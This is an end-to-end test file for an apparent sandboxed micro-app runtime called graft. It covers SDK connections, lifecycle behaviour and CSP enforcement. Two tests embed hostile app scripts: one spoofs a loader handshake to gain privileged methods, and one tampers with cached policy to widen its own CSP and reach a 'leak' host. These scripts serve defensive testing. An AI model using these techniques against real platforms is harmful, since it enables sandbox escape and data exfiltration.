// The whole stack: createHost on the host page, connect() from the runtime's /__graft/sdk/app.js in the apps.
import { expect, test } from "@playwright/test";
import type { Page } from "@playwright/test";
import { createHash } from "node:crypto";

type Full = {
  install(files: Record<string, string>): Promise<{ appId: string; version: string }>;
  mount(appId: string, o?: { route?: string; autoHeight?: boolean | { min?: number; max?: number } }): Promise<{ id: string; frameId: string; state: string }>;
  call(id: string, method: string, ...args: unknown[]): Promise<unknown>;
  hibernate(id: string): Promise<string>;
  resume(id: string): Promise<{ state: string; src: string }>;
  state(): { calls: string[]; states: string[] };
};
declare const fullTest: Full;

const sdkApp = (id: string, version: string, script: string, manifest: object = {}) => ({
  "graft.json": JSON.stringify({ graft: 1, id, version, ...manifest }),
  "index.html": '<!doctype html><meta charset="utf-8"><title>' + id + '</title><h1 id="v">' + version + "</h1>" +
    '<p id="out"></p><script type="module">import { connect } from "/__graft/sdk/app.js";\n' + script + "</script>",
});

async function open(page: Page, query = "") {
  page.on("pageerror", (e) => console.log("pageerror", e.message));
  if (process.env.GRAFT_E2E_TRACE) {
    page.on("response", (r) => { if (r.request().isNavigationRequest() || r.status() >= 400) console.log("res", r.status(), r.fromServiceWorker() ? "sw" : "net", r.url()); });
    page.on("console", (m) => console.log("console", m.text()));
  }
  const rt = process.env.GRAFT_E2E_RUNTIME;
  const q = [rt ? "runtime=" + encodeURIComponent(rt) : "", query].filter(Boolean).join("&");
  await page.goto("/full" + (q ? "?" + q : ""));
  await expect(page).toHaveTitle("ready", { timeout: 15_000 });
}

test("an app connects, calls the host and is called by it", async ({ page }) => {
  await open(page);
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.echo", "1.0.0", [
    "const app = await connect();",
    "app.expose('echo.twice', (x) => x + x);",
    "document.getElementById('out').textContent = await app.call('host', 'e2e.greet', 'echo');",
    "app.ready();",
  ].join("\n")));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.echo"));
  expect(m.state).toBe("ready");
  expect(await page.evaluate((id) => fullTest.call(id, "echo.twice", "ab"), m.id)).toBe("abab");
  const frame = page.frameLocator("#" + m.frameId);
  await expect(frame.locator("#out")).toHaveText("hello echo");
  expect((await page.evaluate(() => fullTest.state())).calls).toEqual(["greet echo from com.e2e.echo"]);
});

test("one app calls another through the host", async ({ page }) => {
  await open(page);
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.provider", "1.0.0", [
    "const app = await connect();",
    "app.expose('provider.add', (a, b, ctx) => ({ sum: a + b, caller: ctx.caller.appId }), { allow: '*' });",
    "app.ready();",
  ].join("\n")));
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.consumer", "1.0.0", [
    "const app = await connect();",
    "app.expose('consumer.run', async () => app.call('com.e2e.provider', 'provider.add', 2, 3));",
    "app.ready();",
  ].join("\n")));
  await page.evaluate(() => fullTest.mount("com.e2e.provider"));
  const c = await page.evaluate(() => fullTest.mount("com.e2e.consumer"));
  expect(await page.evaluate((id) => fullTest.call(id, "consumer.run"), c.id)).toEqual({ sum: 5, caller: "com.e2e.consumer" });
});

test("a container moved in the DOM: the iframe reloads, and the instance gets its new document", async ({ page }) => {
  await open(page);
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.moved", "1.0.0", "const doc = crypto.randomUUID(); const app = await connect(); app.expose('m.doc', () => doc); app.ready();"));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.moved"));
  const before = await page.evaluate((id) => fullTest.call(id, "m.doc"), m.id);
  // Not through the host (instance.moveTo): the page moves the container, as a framework or a custom element may.
  await page.evaluate((frameId) => {
    const box = document.getElementById(frameId)!.parentElement!;
    const elsewhere = document.createElement("section");
    document.body.append(elsewhere);
    elsewhere.append(box);
  }, m.frameId);
  // A call that reaches the old document while it leaves fails (E_DISCONNECTED): ask until the new one answers.
  await expect(async () => {
    expect(await page.evaluate((id) => fullTest.call(id, "m.doc"), m.id)).not.toBe(before);
  }).toPass();
  expect((await page.evaluate(() => fullTest.state())).states).toContain("com.e2e.moved booting→ready");
});

test("hibernate and resume reopen the app directly", async ({ page }) => {
  await open(page);
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.sleepy", "1.0.0", "const app = await connect(); app.expose('s.ping', () => 'pong'); app.ready();"));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.sleepy", { route: "/a/b" }));
  expect(await page.evaluate((id) => fullTest.hibernate(id), m.id)).toBe("hibernated");
  const r = await page.evaluate((id) => fullTest.resume(id), m.id);
  expect(r.state).toBe("ready");
  expect(r.src).not.toContain("/__graft/init");
  expect(await page.evaluate((id) => fullTest.call(id, "s.ping"), m.id)).toBe("pong");
});

test("autoHeight: the frame follows the document's height, within max; app.reportSize takes over", async ({ page }) => {
  await open(page);
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.card", "1.0.0", [
    "document.body.insertAdjacentHTML('beforeend', '<div id=\"box\" style=\"height:300px\"></div>');",
    "const app = await connect();",
    "const height = () => Math.ceil(document.documentElement.getBoundingClientRect().height);",
    "app.expose('card.grow', (px) => { document.getElementById('box').style.height = px + 'px'; return new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(() => r(height())))); });",
    "app.expose('card.report', (px) => app.reportSize(px));",
    "app.ready();",
  ].join("\n")));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.card", { autoHeight: { max: 900 } }));
  const frameHeight = () => page.evaluate((id) => document.getElementById(id)!.getBoundingClientRect().height, m.frameId);
  const grown = (await page.evaluate((id) => fullTest.call(id, "card.grow", 500), m.id)) as number;
  await expect.poll(frameHeight).toBe(grown);
  await page.evaluate((id) => fullTest.call(id, "card.grow", 2000), m.id);
  await expect.poll(frameHeight).toBe(900);
  await page.evaluate((id) => fullTest.call(id, "card.report", 420), m.id);
  await expect.poll(frameHeight).toBe(420);
  // The document's own reports have stopped.
  await page.evaluate((id) => fullTest.call(id, "card.grow", 100), m.id);
  await page.waitForTimeout(200);
  expect(await frameHeight()).toBe(420);
});

test("an app checks the arguments of its contract methods, with a chunk only such apps load", async ({ page }) => {
  const sdk = new Set<string>();
  page.on("request", (r) => { const u = new URL(r.url()); if (u.pathname.startsWith("/__graft/sdk/")) sdk.add(u.pathname); });
  await open(page);
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.schema", "1.0.0", [
    "import { defineContract, method } from '/__graft/sdk/app.js';",
    "const int = { '~standard': { version: 1, vendor: 'e2e', validate: (v) => Number.isInteger(v) ? { value: v } : { issues: [{ message: 'not an integer' }] } } };",
    "const M = defineContract('m', { methods: { half: method({ args: [int] }) } });",
    "const app = await connect();",
    "app.expose(M, { half: (n) => n / 2 });",
    "app.ready();",
  ].join("\n")));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.schema"));
  expect(await page.evaluate((id) => fullTest.call(id, "m.half", 4), m.id)).toBe(2);
  const bad = await page.evaluate((id) => fullTest.call(id, "m.half", 1.5).then(() => "ok", (e) => e.code + " " + e.detail?.issues?.[0]?.message), m.id);
  expect(bad).toBe("E_SERIALIZE not an integer");
  expect([...sdk].some((p) => p.startsWith("/__graft/sdk/chunks/schemas-"))).toBe(true);
});

test("the SDK's storage chunk loads only for apps that use storage", async ({ page }) => {
  const sdkFiles = new Map<string, Set<string>>();
  page.on("request", (r) => {
    const u = new URL(r.url());
    if (!u.pathname.startsWith("/__graft/sdk/")) return;
    const key = u.hostname.split(".")[0]!;
    if (!sdkFiles.has(key)) sdkFiles.set(key, new Set());
    sdkFiles.get(key)!.add(u.pathname.slice("/__graft/sdk/".length));
  });
  await open(page);
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.plain", "1.0.0", "const app = await connect(); app.expose('p.ok', () => 1); app.ready();"));
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.store", "1.0.0", [
    "const app = await connect();",
    "const dir = await app.storage.app();",
    "await dir.file('a.txt').writeText('x');",
    "app.expose('s.read', () => dir.file('a.txt').readText());",
    "app.ready();",
  ].join("\n")));
  const plain = await page.evaluate(() => fullTest.mount("com.e2e.plain"));
  const store = await page.evaluate(() => fullTest.mount("com.e2e.store"));
  expect(await page.evaluate((id) => fullTest.call(id, "s.read"), store.id)).toBe("x");
  expect(await page.evaluate((id) => fullTest.call(id, "p.ok"), plain.id)).toBe(1);
  const origins = [...sdkFiles.keys()];
  expect(origins.length).toBe(2);
  const [a, b] = origins.map((k) => [...sdkFiles.get(k)!]);
  const withStorage = a!.some((n) => n.startsWith("chunks/storage-")) ? a! : b!;
  const without = withStorage === a ? b! : a!;
  expect(withStorage.some((n) => n.startsWith("chunks/storage-"))).toBe(true);
  expect(without.some((n) => n.startsWith("chunks/storage-"))).toBe(false);
  expect([...a!, ...b!].some((n) => n.startsWith("chunks/schemas-"))).toBe(false);
  expect(without).toContain("app.js");
  const headers = await page.frameLocator("#" + plain.frameId).locator("body").evaluate(async () => {
    const r = await fetch("/__graft/sdk/app.js");
    return { status: r.status, type: r.headers.get("content-type"), corp: r.headers.get("cross-origin-resource-policy") };
  });
  expect(headers).toEqual({ status: 200, type: "text/javascript; charset=utf-8", corp: "cross-origin" });
});

test("a ready app cannot get the loader's methods by saying hello as a loader", async ({ page }) => {
  await open(page);
  // After it is ready, the app's own document opens a second handshake as role "loader" and asks for its plan.
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.sneaky", "1.0.0", [
    "const app = await connect();",
    "app.ready();",
    "const out = (t) => { document.getElementById('out').textContent = t; };",
    "setTimeout(() => {",
    "  const onMessage = (e) => {",
    "    if (e.source !== parent || e.data?.graft !== 'welcome') return;",
    "    removeEventListener('message', onMessage);",
    "    if (e.data.error || !e.ports[0]) return out('refused: ' + (e.data.error?.code ?? 'no port'));",
    "    const port = e.ports[0];",
    "    port.onmessage = (m) => { if (m.data.t === 'ret') out('got the plan'); else if (m.data.t === 'err') out('denied: ' + m.data.e.code); };",
    "    port.postMessage({ t: 'sync', methods: [], events: [], subs: [] });",
    "    port.postMessage({ t: 'call', id: 1, to: { kind: 'host' }, m: 'graft.boot.begin', a: [{}] });",
    "  };",
    "  addEventListener('message', onMessage);",
    "  parent.postMessage({ graft: 'hello', v: [1, 1], role: 'loader', sdk: 'x', caps: [] }, '*');",
    "}, 300);",
  ].join("\n")));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.sneaky"));
  const result = page.frameLocator("#" + m.frameId).locator("#out");
  await expect(result).toHaveText(/^(refused|denied): E_ACCESS_DENIED$/, { timeout: 10_000 });
});

// The documented weakness of a CSP set by the service worker (docs/design/01 §6.3): the app shares an origin with
// its package cache, so it can widen the CSP of its next load. It edits the cached index, drops the service worker so
// that a new one reads the edited index, and fetches another origin of the runtime domain when it is opened again (the
// host page's origin would not do: a page on an https runtime origin cannot reach http://localhost whatever its CSP).
const widening = () => [
  "const app = await connect();",
  "const say = (t) => app.call('host', 'e2e.greet', t);",
  "if (!localStorage.getItem('widened')) {",
  "  const meta = await caches.open('graft-v1-meta');",
  "  const { contentHash } = await (await meta.match('/__graft/meta/current')).json();",
  "  const key = '/__graft/meta/pkg/' + contentHash;",
  "  const idx = await (await meta.match(key)).json();",
  "  idx.policy.csp = idx.policy.csp.replace(\"connect-src 'self'\", 'connect-src *');",
  "  await meta.put(key, new Response(JSON.stringify(idx), { headers: { 'content-type': 'application/json' } }));",
  "  for (const r of await navigator.serviceWorker.getRegistrations()) await r.unregister();",
  "  localStorage.setItem('widened', '1');",
  "  await say('widened');",
  "} else {",
  "  const target = location.protocol + '//leak.' + location.host.slice(location.host.indexOf('.') + 1) + '/leak';",
  "  await say(await fetch(target, { mode: 'no-cors' }).then(() => 'leaked', () => 'blocked'));",
  "}",
  "app.ready();",
].join("\n");

test("without enforceCsp, an app can widen the CSP of its next load", async ({ page, browserName }) => {
  await open(page, "enforceCsp=0");
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.widen", "1.0.0", widening()));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.widen"));
  expect(await page.locator("#" + m.frameId).getAttribute("csp")).toBeNull();
  await page.evaluate((id) => fullTest.hibernate(id), m.id);
  await page.evaluate((id) => fullTest.resume(id), m.id);
  // WebKit: the caches from before the registration went away do not reach the new worker, so the loader writes the
  // package again into new ones, and the widened index goes with the old caches.
  const second = browserName === "webkit" ? "blocked" : "leaked";
  expect((await page.evaluate(() => fullTest.state())).calls).toEqual(["greet widened from com.e2e.widen", "greet " + second + " from com.e2e.widen"]);
});

test("with enforceCsp, Chromium refuses a document whose CSP the app widened", async ({ page, browserName }) => {
  test.skip(browserName !== "chromium", "CSP Embedded Enforcement is Chromium's");
  await open(page, "readyTimeoutMs=3000");
  await page.evaluate((f) => fullTest.install(f), sdkApp("com.e2e.widen", "1.0.0", widening()));
  const m = await page.evaluate(() => fullTest.mount("com.e2e.widen"));
  expect(await page.locator("#" + m.frameId).getAttribute("csp")).toContain("connect-src 'self'");
  await page.evaluate((id) => fullTest.hibernate(id), m.id);
  const resumed = await page.evaluate((id) => fullTest.resume(id).then(() => "ready", (e) => String(e)), m.id);
  expect(resumed).toContain("did not become ready");
  expect((await page.evaluate(() => fullTest.state())).calls).toEqual(["greet widened from com.e2e.widen"]);
});

// An app's own root document, on its runtime origin (local or real): not the host page, the loader or an error page.
const APP_ROOT = /^https?:\/\/[^/]+\/$/;

// Apps whose scripts need a nonce, a hash or 'strict-dynamic': with enforceCsp the loader page (script-src 'self')
// cannot meet the app's attribute, so the frame has the loader's while the loader runs and the app's after it.
const keyed = (kind: "nonce" | "hash" | "dynamic") => {
  const id = "com.e2e.keyed-" + kind;
  const main = 'import { connect } from "/__graft/sdk/app.js";\nconst app = await connect();\nawait app.call("host", "e2e.greet", "' + kind + '");\napp.ready();';
  // A hashed inline script's own imports count as parser-inserted, which 'strict-dynamic' refuses: it adds a script.
  const script = kind === "hash" ? 'const s = document.createElement("script"); s.type = "module"; s.src = "/main.js"; document.head.append(s);' : main;
  const hash = "'sha256-" + createHash("sha256").update(script).digest("base64") + "'";
  const sources = { nonce: ["'strict-dynamic'", "'nonce-e2e'"], hash: ["'strict-dynamic'", hash], dynamic: ["'strict-dynamic'"] }[kind];
  return {
    id,
    files: {
      "graft.json": JSON.stringify({ graft: 1, id, version: "1.0.0", csp: { "script-src": sources } }),
      "index.html": '<!doctype html><meta charset="utf-8"><title>' + id + '</title><h1 id="v">1.0.0</h1><script' + (kind === "hash" ? "" : ' type="module"') + (kind === "nonce" ? ' nonce="e2e"' : "") + ">" + script + "</script>",
      "main.js": main,
    },
  };
};

for (const kind of ["nonce", "hash", "dynamic"] as const) {
  test("with enforceCsp, an app whose scripts need " + (kind === "dynamic" ? "'strict-dynamic' alone gets its document" : "a " + kind + " loads cold and warm"), async ({ page, browserName }) => {
    test.skip(browserName !== "chromium", "CSP Embedded Enforcement is Chromium's");
    // "dynamic" waits for the boot to fail: a short timeout. The others load through the loader against what may be a
    // remote runtime origin, and their first hello comes after a chain of fetches (the hash case's injected script).
    await open(page, kind === "dynamic" ? "readyTimeoutMs=6000" : "readyTimeoutMs=15000");
    const a = keyed(kind);
    await page.evaluate((f) => fullTest.install(f), a.files);
    const docOf = async (frameId: string) => {
      const el = await page.$("#" + frameId);
      return (await el!.contentFrame())!.url();
    };
    if (kind === "dynamic") {
      // No script of the app's can run at all: the frame shows its document, not the browser's refusal.
      const started = page.evaluate((id) => fullTest.mount(id).then((m) => m.state, (e) => String(e)), a.id);
      await expect.poll(() => page.frames().map((f) => f.url()).find((u) => APP_ROOT.test(u) || u.startsWith("chrome-error:")) ?? "", { timeout: 5000 }).toMatch(APP_ROOT);
      const frame = page.frames().find((f) => APP_ROOT.test(f.url()))!;
      expect(await frame.locator("#v").textContent()).toBe("1.0.0");
      expect(await page.locator("iframe").getAttribute("csp")).toContain("'strict-dynamic'");
      expect(await started).toContain("did not become ready");
      return;
    }
    const m = await page.evaluate((id) => fullTest.mount(id), a.id);
    expect(m.state).toBe("ready");
    expect(await page.locator("#" + m.frameId).getAttribute("csp")).toContain("'strict-dynamic'");
    expect(await docOf(m.frameId)).not.toContain("/__graft/init");
    await page.evaluate((id) => fullTest.hibernate(id), m.id);
    const resumed = await page.evaluate((id) => fullTest.resume(id), m.id);
    expect(resumed.state).toBe("ready");
    expect(resumed.src).not.toContain("/__graft/init");
    expect((await page.evaluate(() => fullTest.state())).calls).toEqual(["greet " + kind + " from " + a.id, "greet " + kind + " from " + a.id]);
  });
}

test("with enforceCsp, an app whose origin lost its package while it ran loads again through the loader", async ({ page, browserName }) => {
  test.skip(browserName !== "chromium", "CSP Embedded Enforcement is Chromium's");
  await open(page, "readyTimeoutMs=4000");
  const a = keyed("nonce");
  await page.evaluate((f) => fullTest.install(f), a.files);
  const m = await page.evaluate((id) => fullTest.mount(id), a.id);
  expect(m.state).toBe("ready");
  // The runtime origin forgets the package (the browser evicted it): the app's own reload meets the loader page,
  // which the app's attribute refuses.
  const frame = (await (await page.$("#" + m.frameId))!.contentFrame())!;
  await frame.evaluate(async () => {
    for (const r of await navigator.serviceWorker.getRegistrations()) await r.unregister();
    for (const k of await caches.keys()) await caches.delete(k);
    location.reload();
  }).catch(() => undefined);
  await expect.poll(() => page.frames().some((f) => f.url().startsWith("chrome-error:")), { timeout: 3000 }).toBe(true);
  await expect.poll(async () => (await page.evaluate(() => fullTest.state())).calls.length, { timeout: 15_000 }).toBe(2);
  const again = page.frames().find((f) => APP_ROOT.test(f.url()))!;
  expect(await again.locator("#v").textContent()).toBe("1.0.0");
});
